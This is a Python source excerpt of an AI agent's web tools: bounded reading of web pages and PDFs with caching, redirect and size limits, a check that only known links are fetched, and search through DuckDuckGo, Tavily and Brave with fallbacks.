        max_lines: int = _WEB_PAGE_MAX_LINES,
        query: str | None = None,
        page_number: int | None = None,
        refresh: bool = False,
    ) -> List[Dict]:
        """Read a bounded HTML/text range or one page of an external PDF.

        A page read in the last few days comes from this project's web cache
        unless ``refresh`` asks for the live page.
        """

        if not isinstance(refresh, bool):
            raise _web_page_error("refresh must be true or false")
        if start_line is not None and not _positive_int(start_line):
            raise _web_page_error("start_line must be a one-based positive integer")
        if page_number is not None and not _positive_int(page_number):
            raise _web_page_error("page_number must be a one-based positive integer")
        if (
            not _positive_int(max_lines)
            or max_lines > _WEB_PAGE_MAX_LINES
        ):
            raise _web_page_error(
                f"max_lines must be between 1 and {_WEB_PAGE_MAX_LINES}"
            )
        if query is not None:
            if not isinstance(query, str) or not query.strip():
                raise _web_page_error("query must be non-blank when provided")
            if len(query) > 500:
                raise _web_page_error("query must be at most 500 characters")
            if start_line is not None:
                raise _web_page_error("query mode cannot be combined with start_line")
        try:
            requested_url = _normalize_web_url(url)
        except ValueError as exc:
            raise _web_page_error(str(exc)) from exc
        if not await self.web_url_is_known(requested_url):
            raise _web_page_error(
                "This link did not come from a search result in this run, the user's "
                "messages, or the project's saved links, so it is not read. Ask the user "
                "to send the link in a message if they want it read."
            )

        snapshot = None if refresh else self._get_web_page_snapshot(requested_url)
        if snapshot is None and not refresh:
            snapshot = await self._cached_web_page_snapshot(requested_url)
            if snapshot is not None:
                self._store_web_page_snapshot(snapshot)
                self._remember_page_links(snapshot)
        if snapshot is None:
            snapshot = await self._fetch_web_page_snapshot(requested_url)
            self._store_web_page_snapshot(snapshot)
            await self._cache_web_page_snapshot(snapshot)
            self._remember_page_links(snapshot)

        results = self._read_web_snapshot(
            snapshot,
            start_line=start_line,
            max_lines=max_lines,
            query=query,
            page_number=page_number,
        )
        wall = getattr(snapshot, "access_wall", None)
        if wall is not None:
            for result in results:
                result["access"] = wall.kind
                result["note"] = wall.note()
        if snapshot.cached_at is not None:
            fetched_at = snapshot.cached_at.isoformat(timespec="minutes")
            for result in results:
                result["fetched_at"] = fetched_at
                result["note"] = (
                    f"Read from this project's copy of the page, fetched {fetched_at}. "
                    "Call again with refresh=true if the live page may have changed."
                )
        return results

    def _remember_page_links(self, snapshot: _WebPageSnapshot | _WebPdfSnapshot) -> None:
        # A link written on a page the run read may be followed: its exact
        # URL was not built by the model, so it cannot carry the user's data.
        texts = snapshot.pages if isinstance(snapshot, _WebPdfSnapshot) else (snapshot.text,)
        self._remember_result_urls([
            {"url": found} for text in texts for found in _URL_IN_TEXT.findall(text or "")
        ])

    def _read_web_snapshot(
        self,
        snapshot: _WebPageSnapshot | _WebPdfSnapshot,
        *,
        start_line: int | None,
        max_lines: int,
        query: str | None,
        page_number: int | None,
    ) -> List[Dict]:
        if isinstance(snapshot, _WebPdfSnapshot):
            return self._read_web_pdf_page(
                snapshot,
                start_line=start_line,
                max_lines=max_lines,
                query=query,
                page_number=page_number,
            )
        if page_number is not None:
            raise _web_page_error("page_number is only supported for PDF responses")

        lines = snapshot.text.splitlines()
        total_lines = len(lines)
        if query is not None:
            match = self._find_web_page_query_range(lines, query, max_lines)
            if match is None:
                raise _web_page_error("query did not match readable webpage text")
            start_line, end_line, match_line = match
        else:
            start_line = start_line or 1
            end_line = min(total_lines, start_line + max_lines - 1)
            match_line = None

        if start_line > total_lines:
            raise _web_page_error(
                f"start_line {start_line} is beyond the page's {total_lines} lines"
            )

        excerpt = "\n".join(lines[start_line - 1 : end_line])
        metadata = self._web_page_metadata(snapshot)
        if query is not None:
            metadata["target_query"] = query
        source_context = {
            "source_kind": "web_page",
            "canonical_url": snapshot.final_url,
            "content_hash": snapshot.content_hash,
            "locator": {
                "kind": "text_lines",
                "start_line": start_line,
                "end_line": end_line,
            },
            "excerpt": excerpt,
            "metadata": metadata,
        }
        result = {
            "title": snapshot.title or "Untitled webpage",
            "url": snapshot.final_url,
            "content": excerpt,
            "start_line": start_line,
            "end_line": end_line,
            "total_lines": total_lines,
            "has_more": end_line < total_lines,
            "next_start_line": end_line + 1 if end_line < total_lines else None,
            "content_hash": snapshot.content_hash,
            "source_kind": "web_page",
            "source_context": source_context,
        }
        if query is not None:
            result["query"] = query
            result["match_line"] = match_line
        return [result]

    @staticmethod
    def _read_web_pdf_page(
        snapshot: _WebPdfSnapshot,
        *,
        start_line: int | None,
        max_lines: int,
        query: str | None,
        page_number: int | None,
    ) -> List[Dict]:
        """Return one bounded PDF page passage without flattening page provenance."""

        if query is not None:
            raise _web_page_error("query mode is not supported for PDF responses")
        page_number = page_number or 1
        total_pages = len(snapshot.pages)
        if page_number > total_pages:
            raise _web_page_error(
                f"page_number {page_number} is beyond the PDF's {total_pages} pages"
            )
        page_text = snapshot.pages[page_number - 1]
        if not page_text:
            raise _web_page_error(
                f"PDF page {page_number} did not contain readable text"
            )

        lines = page_text.splitlines()
        total_lines = len(lines)
        start_line = start_line or 1
        if start_line > total_lines:
            raise _web_page_error(
                f"start_line {start_line} is beyond PDF page {page_number}'s "
                f"{total_lines} lines"
            )
        end_line = min(total_lines, start_line + max_lines - 1)
        excerpt = "\n".join(lines[start_line - 1 : end_line])
        metadata = WebTools._web_pdf_metadata(snapshot)
        metadata.update(
            {
                "page_start_line": start_line,
                "page_end_line": end_line,
                "page_total_lines": total_lines,
            }
        )
        source_context = {
            "source_kind": "web_pdf",
            "canonical_url": snapshot.final_url,
            "content_hash": snapshot.content_hash,
            "locator": {"kind": "pdf_page", "page": page_number},
            "excerpt": excerpt,
            "metadata": metadata,
        }
        return [
            {
                "title": snapshot.title or "Untitled PDF",
                "url": snapshot.final_url,
                "content": excerpt,
                "page_number": page_number,
                "start_line": start_line,
                "end_line": end_line,
                "total_lines": total_lines,
                "total_pages": total_pages,
                "has_more": end_line < total_lines,
                "next_start_line": end_line + 1 if end_line < total_lines else None,
                "content_hash": snapshot.content_hash,
                "source_kind": "web_pdf",
                "source_context": source_context,
            }
        ]

    @staticmethod
    def _find_web_page_query_range(
        lines: List[str],
        query: str,
        max_lines: int,
    ) -> tuple[int, int, int] | None:
        """Return the highest-scoring bounded canonical line range for a query."""

        normalized_query = re.sub(r"\s+", " ", query.casefold()).strip()
        terms = tuple(dict.fromkeys(re.findall(r"\w{2,}", normalized_query)))
        if not terms:
            raise _web_page_error("query must contain searchable text")

        best_match = None
        context_before = min(2, max_lines - 1)
        for index, line in enumerate(lines):
            normalized_line = line.casefold()
            line_terms = [term for term in terms if term in normalized_line]
            if not line_terms:
                continue

            start_index = max(0, index - context_before)
            end_index = min(len(lines), start_index + max_lines)
            window = "\n".join(lines[start_index:end_index]).casefold()
            matched_terms = sum(term in window for term in terms)
            score = matched_terms * 10 + len(line_terms)
            if normalized_query in window:
                score += 50
            if normalized_query in normalized_line:
                score += 25
            if line.lstrip().startswith("#"):
                score += 2
            candidate = (score, -start_index, -index, start_index, end_index, index)
            if best_match is None or candidate > best_match:
                best_match = candidate

        if best_match is None:
            return None
        _, _, _, start_index, end_index, match_index = best_match
        return start_index + 1, end_index, match_index + 1

    @staticmethod
    def _web_cache_ttl_days() -> int:
        try:
            return ConfigManager.get().config.developer_settings.web_cache.ttl_days
        except RuntimeError:  # no configuration loaded: keep pages in the run only
            return 0

    def _web_page_cache(self) -> WebPageCache | None:
        postgres = getattr(self, "postgres", None)
        user_name = getattr(self, "user_name", None)
        project_id = getattr(self, "project_id", None)
        if postgres is None or not user_name or not project_id:
            return None
        return WebPageCache(postgres, user_name=user_name, project_id=project_id)

    async def _cached_web_page_snapshot(
        self, url: str
    ) -> _WebPageSnapshot | _WebPdfSnapshot | None:
        """A copy of the page from this project's web cache, if still live."""
        cache = self._web_page_cache()
        ttl_days = self._web_cache_ttl_days()
        if cache is None or ttl_days <= 0:
            return None
        try:
            row = await cache.get(url, ttl_days=ttl_days)
        except Exception:
            # The cache only saves a fetch; reading live is always correct.
            logger.exception("Web page cache read failed; fetching the page")
            return None
        if row is None:
            return None
        if row["kind"] == "pdf":
            return _WebPdfSnapshot(
                requested_url=url,
                final_url=row["final_url"],
                title=row.get("title"),
                pages=tuple(row["pdf_pages"]),
                content_hash=row["content_hash"],
                cached_at=row["fetched_at"],
            )
        return _WebPageSnapshot(
            requested_url=url,
            final_url=row["final_url"],
            title=row.get("title"),
            text=row["page_text"],
            content_hash=row["content_hash"],
            html_canonical_url=row.get("html_canonical_url"),
            cached_at=row["fetched_at"],
        )

    async def _cache_web_page_snapshot(
        self, snapshot: _WebPageSnapshot | _WebPdfSnapshot
    ) -> None:
        """Keep a freshly fetched page for later runs of this project."""
        cache = self._web_page_cache()
        ttl_days = self._web_cache_ttl_days()
        if cache is None or ttl_days <= 0:
            return
        if getattr(snapshot, "access_wall", None) is not None:
            # A wall is not the page: a later run should try the page again.
            return
        is_pdf = isinstance(snapshot, _WebPdfSnapshot)
        try:
            await cache.put(
                final_url=snapshot.final_url,
                requested_urls=[snapshot.requested_url],
                content_hash=snapshot.content_hash,
                title=snapshot.title,
                page_text=None if is_pdf else snapshot.text,
                pdf_pages=snapshot.pages if is_pdf else None,
                html_canonical_url=None if is_pdf else snapshot.html_canonical_url,
                ttl_days=ttl_days,
            )
        except Exception:
            logger.exception("Web page cache write failed; the read is unaffected")

    def _get_web_page_snapshot(
        self, url: str
    ) -> _WebPageSnapshot | _WebPdfSnapshot | None:
        snapshots = getattr(self, "_web_page_snapshots", None)
        aliases = getattr(self, "_web_page_snapshot_aliases", None)
        if not isinstance(snapshots, OrderedDict) or not isinstance(aliases, dict):
            return None
        final_url = aliases.get(url, url)
        snapshot = snapshots.get(final_url)
        if snapshot is not None:
            snapshots.move_to_end(final_url)
        return snapshot

    def _store_web_page_snapshot(
        self, snapshot: _WebPageSnapshot | _WebPdfSnapshot
    ) -> None:
        snapshots = getattr(self, "_web_page_snapshots", None)
        aliases = getattr(self, "_web_page_snapshot_aliases", None)
        if not isinstance(snapshots, OrderedDict):
            snapshots = OrderedDict()
            self._web_page_snapshots = snapshots
        if not isinstance(aliases, dict):
            aliases = {}
            self._web_page_snapshot_aliases = aliases

        snapshots[snapshot.final_url] = snapshot
        snapshots.move_to_end(snapshot.final_url)
        aliases[snapshot.requested_url] = snapshot.final_url
        aliases[snapshot.final_url] = snapshot.final_url
        while len(snapshots) > _WEB_PAGE_SNAPSHOT_LIMIT:
            evicted_url, _ = snapshots.popitem(last=False)
            for alias, target in tuple(aliases.items()):
                if target == evicted_url:
                    del aliases[alias]

    @staticmethod
    def _web_page_metadata(snapshot: _WebPageSnapshot) -> Dict:
        metadata = WebTools._web_read_metadata(snapshot)
        if snapshot.html_canonical_url:
            metadata["html_canonical_url"] = snapshot.html_canonical_url
        return metadata

    @staticmethod
    def _web_pdf_metadata(snapshot: _WebPdfSnapshot) -> Dict:
        return WebTools._web_read_metadata(snapshot)

    @staticmethod
    def _web_read_metadata(snapshot: _WebPageSnapshot | _WebPdfSnapshot) -> Dict:
        metadata: Dict[str, str] = {}
        if snapshot.title:
            metadata["title"] = snapshot.title
        if snapshot.requested_url != snapshot.final_url:
            metadata["requested_url"] = snapshot.requested_url
        domain = urlsplit(snapshot.final_url).hostname
        if domain:
            metadata["domain"] = domain
        return metadata

    async def _fetch_web_page_snapshot(
        self, requested_url: str
    ) -> _WebPageSnapshot | _WebPdfSnapshot:
        client = self._get_web_page_client()

        current_url = requested_url
        for redirect_count in range(_WEB_PAGE_MAX_REDIRECTS + 1):
            try:
                async with client.stream("GET", current_url) as response:
                    if response.is_redirect:
                        location = response.headers.get("location")
                        if not location:
                            raise _web_page_error("webpage redirect did not include a location")
                        if redirect_count >= _WEB_PAGE_MAX_REDIRECTS:
                            raise _web_page_error("webpage redirect limit exceeded")
                        try:
                            current_url = _normalize_web_url(
                                urljoin(current_url, location)
                            )
                        except ValueError as exc:
                            raise _web_page_error(
                                f"webpage redirect was rejected: {exc}"
                            ) from exc
                        continue

                    if not 200 <= response.status_code < 300:
                        raise _web_page_error(
                            f"webpage request returned HTTP {response.status_code}"
                        )
                    content_type = response.headers.get("content-type", "")
                    media_type = content_type.partition(";")[0].strip().lower()
                    if media_type not in _WEB_PAGE_CONTENT_TYPES:
                        raise _web_page_error(
                            "webpage response has an unsupported content type"
                        )
                    body = await self._read_bounded_web_response(response)
            except ToolExecutionError:
                raise
            except httpx.TimeoutException as exc:
                raise _web_page_error(
                    "webpage request timed out",
                    retryable=True,
                ) from exc
            except httpx.HTTPError as exc:
                raise _web_page_error(
                    f"webpage request failed: {exc}",
                    retryable=True,
                ) from exc
            except ValueError as exc:
                raise _web_page_error(f"webpage request failed: {exc}") from exc

            if media_type == "application/pdf":
                return self._extract_web_pdf_snapshot(
                    body,
                    requested_url=requested_url,
                    final_url=current_url,
                )

            title, canonical_text, html_canonical_url, wall = self._extract_web_page(
                body,
                media_type=media_type,
                final_url=current_url,
                requested_url=requested_url,
            )
            if wall is not None:
                logger.info(
                    "Web page read looks like a {} ({}): {}",
                    wall.kind, wall.reason, urlsplit(current_url).hostname,
                )
            content_hash = hashlib.sha256(canonical_text.encode("utf-8")).hexdigest()
            return _WebPageSnapshot(
                requested_url=requested_url,
                final_url=current_url,
                title=title,
                text=canonical_text,
                content_hash=content_hash,
                html_canonical_url=html_canonical_url,
                access_wall=wall,
            )

        raise _web_page_error("webpage redirect limit exceeded")

    @staticmethod
    def _extract_web_pdf_snapshot(
        body: bytes,
        *,
        requested_url: str,
        final_url: str,
    ) -> _WebPdfSnapshot:
        """Extract bounded page text while retaining the fetched PDF's identity."""

        try:
            reader = PdfReader(BytesIO(body))
            if len(reader.pages) > _WEB_PDF_MAX_PAGES:
                raise _web_page_error(
                    f"PDF exceeds the {_WEB_PDF_MAX_PAGES}-page extraction limit"
                )
            pages = []
            extracted_characters = 0
            extracted_lines = 0
            for page in reader.pages:
                text = WebTools._normalize_web_text(page.extract_text() or "")
                if text:
                    extracted_characters += len(text)
                    extracted_lines += len(text.splitlines())
                    if extracted_characters > _WEB_PAGE_MAX_EXTRACTED_CHARACTERS:
                        raise _web_page_error(
                            "PDF extracted text exceeds the character limit"
                        )
                    if extracted_lines > _WEB_PAGE_MAX_EXTRACTED_LINES:
                        raise _web_page_error("PDF extracted text exceeds the line limit")
                pages.append(text or None)
            if not any(pages):
                raise _web_page_error("PDF did not contain readable text")
            title = getattr(reader.metadata, "title", None)
        except ToolExecutionError:
            raise
        except Exception as exc:
            raise _web_page_error("PDF could not be extracted") from exc

        return _WebPdfSnapshot(
            requested_url=requested_url,
            final_url=final_url,
            title=title.strip() if isinstance(title, str) and title.strip() else None,
            pages=tuple(pages),
            content_hash=hashlib.sha256(body).hexdigest(),
        )

    @staticmethod
    async def _read_bounded_web_response(response: httpx.Response) -> bytes:
        declared_length = response.headers.get("content-length")
        if declared_length:
            try:
                if int(declared_length) > _WEB_PAGE_MAX_RESPONSE_BYTES:
                    raise _web_page_error("webpage response exceeds the byte limit")
            except ValueError as exc:
                raise _web_page_error("webpage response has an invalid Content-Length") from exc

        body = bytearray()
        async for chunk in response.aiter_bytes():
            if len(body) + len(chunk) > _WEB_PAGE_MAX_RESPONSE_BYTES:
                raise _web_page_error("webpage response exceeds the byte limit")
            body.extend(chunk)
        return bytes(body)

    @staticmethod
    def _extract_web_page(
        body: bytes,
        *,
        media_type: str,
        final_url: str,
        requested_url: str | None = None,
    ) -> tuple[str | None, str, str | None, AccessWall | None]:
        markup = None
        if media_type == "text/plain":
            extracted = body.decode("utf-8", errors="replace")
            title = None
            html_canonical_url = None
        else:
            html = body.decode("utf-8", errors="replace")
            soup = BeautifulSoup(html, "html.parser")
            # The wall check needs the scripts and forms stripped below.
            markup = page_markup(soup)
            title_tag = soup.find("title")
            title = (
                title_tag.get_text(" ", strip=True)
                if title_tag is not None
                else None
            )
            for tag in soup.find_all(_WEB_PAGE_REMOVE_TAGS):
                tag.decompose()
            html_canonical_url = WebTools._html_canonical_url(soup, final_url)
            content_root = soup.find("main") or soup.find("article") or soup.body or soup
            extracted = MarkItDown().convert_stream(
                BytesIO(str(content_root).encode("utf-8")),
                file_extension=".html",
                url=final_url,
            ).text_content

        canonical_text = WebTools._normalize_web_text(extracted)
        if not canonical_text:
            raise _web_page_error("webpage did not contain readable text")
        wall = detect_access_wall(
            markup, text=canonical_text,
            requested_url=requested_url or final_url, final_url=final_url,
        )
        return title, canonical_text, html_canonical_url, wall

    @staticmethod
    def _html_canonical_url(soup: BeautifulSoup, final_url: str) -> str | None:
        link = soup.find(
            "link",
            rel=lambda values: values
            and "canonical" in {str(value).casefold() for value in values},
        )
        href = link.get("href") if link is not None else None
        if not isinstance(href, str) or not href.strip():
            return None
        try:
            return _normalize_web_url(urljoin(final_url, href))
        except ValueError:
            return None

    @staticmethod
    def _normalize_web_text(value: str) -> str:
        lines = []
        character_count = 0
        for raw_line in value.replace("\r\n", "\n").replace("\r", "\n").split("\n"):
            line = re.sub(r"\s+", " ", raw_line).strip()
            if not line:
                continue
            character_count += len(line)
            if character_count > _WEB_PAGE_MAX_EXTRACTED_CHARACTERS:
                raise _web_page_error("webpage extracted text exceeds the character limit")
            lines.append(line)
            if len(lines) > _WEB_PAGE_MAX_EXTRACTED_LINES:
                raise _web_page_error("webpage extracted text exceeds the line limit")
        return "\n".join(lines)

    async def _search_duckduckgo(
        self, query: str, limit: int, freshness: str = None
    ) -> List[Dict]:
        """Free web search via DuckDuckGo — no API key required."""
        loop = asyncio.get_running_loop()
        try:
            if DDGS is None:
                raise ToolExecutionError(
                    "search_web",
                    "DuckDuckGo search dependency is unavailable",
                )
            ddgs = DDGS()
            timelimit = {"pd": "d", "pw": "w", "pm": "m", "py": "y"}.get(freshness)

            raw = await loop.run_in_executor(
                None,
                partial(
                    ddgs.text, query, max_results=_clamp_limit(limit, 10),
                    timelimit=timelimit,
                ),
            )

            if not raw:
                return []

            results = []
            for r in raw:
                results.append(
                    {
                        "title": r.get("title", "Untitled"),
                        "url": r.get("href", r.get("link", "")),
                        "snippet": r.get("body", r.get("snippet", "")),
                        "_source_provider": "duckduckgo",
                    }
                )
            return results
        except ToolExecutionError:
            raise
        except Exception as e:
            logger.error(f"DuckDuckGo search failed: {e}")
            raise ToolExecutionError(
                "search_web",
                "DuckDuckGo search failed",
                retryable=True,
            ) from e

    async def _search_tavily(
        self, query: str, limit: int, api_key: str, freshness: str = None
    ) -> List[Dict]:
        """Web search via Tavily API"""
        url = "https://api.tavily.com/search"
        payload = {
            "api_key": api_key,
            "query": query,
            "max_results": _clamp_limit(limit, 10),
            "search_depth": "basic",
            "include_answer": False,
        }
        if freshness in _TAVILY_TIME_RANGES:
            payload["time_range"] = _TAVILY_TIME_RANGES[freshness]

        try:
            response = await self._get_http_client().post(
                url, json=payload, timeout=10.0
            )

            if response.status_code == 401:
                logger.warning("Tavily API key invalid, falling back to DuckDuckGo")
                return await self._search_duckduckgo(query, limit, freshness)
            if response.status_code == 429:
                logger.warning("Tavily rate limit hit, falling back to DuckDuckGo")
                return await self._search_duckduckgo(query, limit, freshness)

            response.raise_for_status()
            data = response.json()

            results = []
            for r in data.get("results", []):
                results.append(
                    {
                        "title": r.get("title", "Untitled"),
                        "url": r.get("url", ""),
                        "snippet": r.get("content", ""),
                        "_source_provider": "tavily",
                    }
                )

            if not results:
                return []
            return results
        except httpx.TimeoutException:
            logger.warning("Tavily timed out, falling back to DuckDuckGo")
            return await self._search_duckduckgo(query, limit, freshness)
        except Exception as e:
            logger.error(f"Tavily search failed: {e}")
            return await self._search_duckduckgo(query, limit, freshness)

    async def _search_brave(
        self, query: str, limit: int, api_key: str, freshness: str = None
    ) -> List[Dict]:
        """Premium web search via Brave Search API."""
        url = "https://api.search.brave.com/res/v1/web/search"
        headers = {
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "X-Subscription-Token": api_key,
        }
        params = {
            "q": query,
            "count": _clamp_limit(limit, 10),
            "extra_snippets": True,
            "spellcheck": 1,
        }
        if freshness and freshness in ("pd", "pw", "pm", "py"):
            params["freshness"] = freshness

        try:
            response = await self._get_http_client().get(
                url, headers=headers, params=params
            )

            if response.status_code == 401:
                logger.warning("Brave API key invalid, falling back")
                return (
                    await self._search_tavily(
                        query, limit, tavily_api_key(), freshness
                    )
                    if tavily_api_key()
                    else await self._search_duckduckgo(query, limit, freshness)
                )
            if response.status_code == 429:
                logger.warning("Brave rate limit hit, falling back")
                return (
                    await self._search_tavily(
                        query, limit, tavily_api_key(), freshness
                    )
                    if tavily_api_key()
                    else await self._search_duckduckgo(query, limit, freshness)
                )

            response.raise_for_status()
            data = response.json()

            results = []
            for result in data.get("web", {}).get("results", []):
                snippet = result.get("description", result.get("snippet", ""))
                snippet = re.sub(r"<[^>]+>", "", snippet)
                # Append extra snippets for richer context
                extra = result.get("extra_snippets", [])
                if extra:
                    snippet += " ... " + " ... ".join(
                        re.sub(r"<[^>]+>", "", s) for s in extra[:2]
                    )
                results.append(
                    {
                        "title": result.get("title", "Untitled"),
                        "url": result.get("url", ""),
                        "snippet": snippet,
                        "_source_provider": "brave",
                    }
                )

            if not results:
                return []
            return results
        except httpx.TimeoutException:
            logger.warning("Brave timed out, falling back to DuckDuckGo")
            return await self._search_duckduckgo(query, limit, freshness)
        except Exception as e:
            logger.error(f"Brave search failed: {e}")
            return await self._search_duckduckgo(query, limit, freshness)

    async def _news_brave(
        self, query: str, limit: int, api_key: str, freshness: str = "pw"
    ) -> List[Dict]:
        """News search via Brave News API."""
        url = "https://api.search.brave.com/res/v1/news/search"
        headers = {
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "X-Subscription-Token": api_key,
        }
        params = {
            "q": query,
            "count": _clamp_limit(limit, 20),
            "spellcheck": 1,
            "freshness": freshness,
        }

        try:
            response = await self._get_http_client().get(
                url, headers=headers, params=params
            )

            if response.status_code in (401, 429):
                logger.warning(f"Brave news API returned {response.status_code}")
                raise ToolExecutionError(
                    "search_news",
                    "Brave News API rejected the request",
                    retryable=response.status_code == 429,
                )

            response.raise_for_status()
            data = response.json()

            results = []
            for article in data.get("results", []):
                snippet = article.get("description", "")
                snippet = re.sub(r"<[^>]+>", "", snippet)
                results.append(
                    {
                        "title": article.get("title", "Untitled"),
                        "url": article.get("url", ""),
                        "snippet": snippet,
                        "source": article.get("meta_url", {}).get("hostname", ""),
                        "date": article.get("age", ""),
                        "_source_provider": "brave",
                    }
                )

            if not results:
                return []
            return results
        except ToolExecutionError:
            raise
        except httpx.TimeoutException as exc:
            logger.warning("Brave news timed out")
            raise ToolExecutionError(
                "search_news", "News search timed out", retryable=True
            ) from exc
        except Exception as e:
            logger.error(f"Brave news search failed: {e}")
            raise ToolExecutionError(
                "search_news", "News search failed", retryable=True
            ) from e


class SearchTools(DocumentSearchTools, WebTools):
    """Combined tool surface used by the agent executor."""
